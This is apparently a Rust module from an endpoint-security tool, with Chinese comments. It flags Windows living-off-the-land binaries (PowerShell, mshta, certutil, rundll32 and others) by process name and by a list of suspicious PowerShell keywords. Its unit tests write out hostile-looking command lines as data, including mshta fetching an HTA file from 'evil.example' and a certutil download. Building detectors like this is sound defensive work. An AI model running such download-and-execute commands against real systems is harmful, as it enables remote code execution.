/// LOLBin 命令行/名称匹配器。
///
/// 只返回稳定的规则 ID（`lolbin:<binary>`），命令行原文由调用方仅留在内存。
#[derive(Debug, Clone, Default)]
pub struct LolbinMatcher;

impl LolbinMatcher {
    pub fn new() -> Self {
        Self
    }

    /// 根据进程名、路径和命令行判断是否命中 LOLBin，并返回规则 ID。
    pub fn match_process(
        &self,
        name: &str,
        path: Option<&str>,
        command_line: Option<&str>,
    ) -> Option<String> {
        let cmd = command_line.unwrap_or("").to_ascii_lowercase();

        let mut candidates: Vec<String> = Vec::new();
        if !name.trim().is_empty() {
            candidates.push(name.to_string());
        }
        if let Some(path) = path {
            if let Some(file) = file_name(path) {
                candidates.push(file.to_string());
            }
        }
        if candidates.is_empty() && !cmd.is_empty() {
            // 退化情况：只有命令行时看首个可执行令牌。
            if let Some(first) = cmd.split_whitespace().next() {
                if let Some(file) = file_name(first.trim_matches('"')) {
                    candidates.push(file.to_string());
                }
            }
        }

        for candidate in candidates {
            let binary = normalize_binary(&candidate);
            if let Some(rule) = match_rule(&binary, &cmd) {
                return Some(rule.to_string());
            }
        }

        None
    }
}

fn file_name(value: &str) -> Option<&str> {
    let trimmed = value.trim().trim_matches('"');
    if trimmed.is_empty() {
        return None;
    }
    Some(trimmed.rsplit(['\\', '/']).next().unwrap_or(trimmed))
}

fn normalize_binary(raw: &str) -> String {
    let lower = raw.trim().trim_matches('"').to_ascii_lowercase();
    let stem = lower.strip_suffix(".exe").unwrap_or(&lower).to_string();
    match stem.as_str() {
        "pwsh" | "powershell" => "powershell".to_string(),
        other => other.to_string(),
    }
}

fn match_rule(binary: &str, cmd: &str) -> Option<&'static str> {
    match binary {
        "powershell" => {
            if looks_suspicious_powershell(cmd) || cmd.contains("-enc") || cmd.contains("http") {
                Some("lolbin:powershell")
            } else if cmd.is_empty() {
                // 只有进程名时仍视为脚本宿主 LOLBin。
                Some("lolbin:powershell")
            } else {
                None
            }
        }
        "cmd" => Some("lolbin:cmd"),
        "wscript" => Some("lolbin:wscript"),
        "cscript" => Some("lolbin:cscript"),
        "mshta" => Some("lolbin:mshta"),
        "rundll32" => Some("lolbin:rundll32"),
        "regsvr32" => Some("lolbin:regsvr32"),
        "installutil" => Some("lolbin:installutil"),
        "certutil" => Some("lolbin:certutil"),
        "bitsadmin" => Some("lolbin:bitsadmin"),
        "msbuild" => Some("lolbin:msbuild"),
        "msiexec" => Some("lolbin:msiexec"),
        "forfiles" => Some("lolbin:forfiles"),
        "curl" => Some("lolbin:curl"),
        "expand" => Some("lolbin:expand"),
        _ => None,
    }
}

fn looks_suspicious_powershell(cmd: &str) -> bool {
    const NEEDLES: &[&str] = &[
        "-enc",
        "-encodedcommand",
        "downloadstring",
        "downloadfile",
        "invoke-webrequest",
        "invoke-expression",
        "invoke-restmethod",
        "frombase64string",
        "net.webclient",
        "start-bitstransfer",
        "iex ",
        "iwr ",
        "-windowstyle hidden",
        "-w hidden",
        "bypass",
        "-nop",
        "-noprofile",
        "http://",
        "https://",
    ];
    NEEDLES.iter().any(|needle| cmd.contains(needle))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn matches_known_lolbins_and_returns_stable_ids() {
        let matcher = LolbinMatcher::new();
        assert_eq!(
            matcher.match_process(
                "powershell.exe",
                None,
                Some("powershell -NoProfile -EncodedCommand SQBFAFgA"),
            ),
            Some("lolbin:powershell".to_string())
        );
        assert_eq!(
            matcher.match_process("pwsh.exe", None, Some("pwsh -enc abc")),
            Some("lolbin:powershell".to_string())
        );
        assert_eq!(
            matcher.match_process("cmd.exe", None, Some("cmd /c whoami")),
            Some("lolbin:cmd".to_string())
        );
        assert_eq!(
            matcher.match_process(
                "mshta.exe",
                Some(r"C:\Windows\System32\mshta.exe"),
                Some("mshta http://evil.example/a.hta"),
            ),
            Some("lolbin:mshta".to_string())
        );
        assert_eq!(
            matcher.match_process("certutil.exe", None, Some("certutil -urlcache -f http://x")),
            Some("lolbin:certutil".to_string())
        );
        assert_eq!(
            matcher.match_process("wscript.exe", None, None),
            Some("lolbin:wscript".to_string())
        );
        assert_eq!(
            matcher.match_process("rundll32.exe", None, None),
            Some("lolbin:rundll32".to_string())
        );
        assert_eq!(
            matcher.match_process("regsvr32.exe", None, None),
            Some("lolbin:regsvr32".to_string())
        );
        assert_eq!(
            matcher.match_process("bitsadmin.exe", None, None),
            Some("lolbin:bitsadmin".to_string())
        );
        assert_eq!(
            matcher.match_process("curl.exe", None, None),
            Some("lolbin:curl".to_string())
        );
    }

    #[test]
    fn derives_binary_from_path_and_ignores_benign_processes() {
        let matcher = LolbinMatcher::new();
        assert_eq!(
            matcher.match_process(
                "",
                Some(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
                Some("powershell -enc abc"),
            ),
            Some("lolbin:powershell".to_string())
        );
        assert_eq!(
            matcher.match_process("notepad.exe", Some(r"C:\Windows\notepad.exe"), None),
            None
        );
        assert_eq!(matcher.match_process("foo.exe", None, None), None);
    }
}
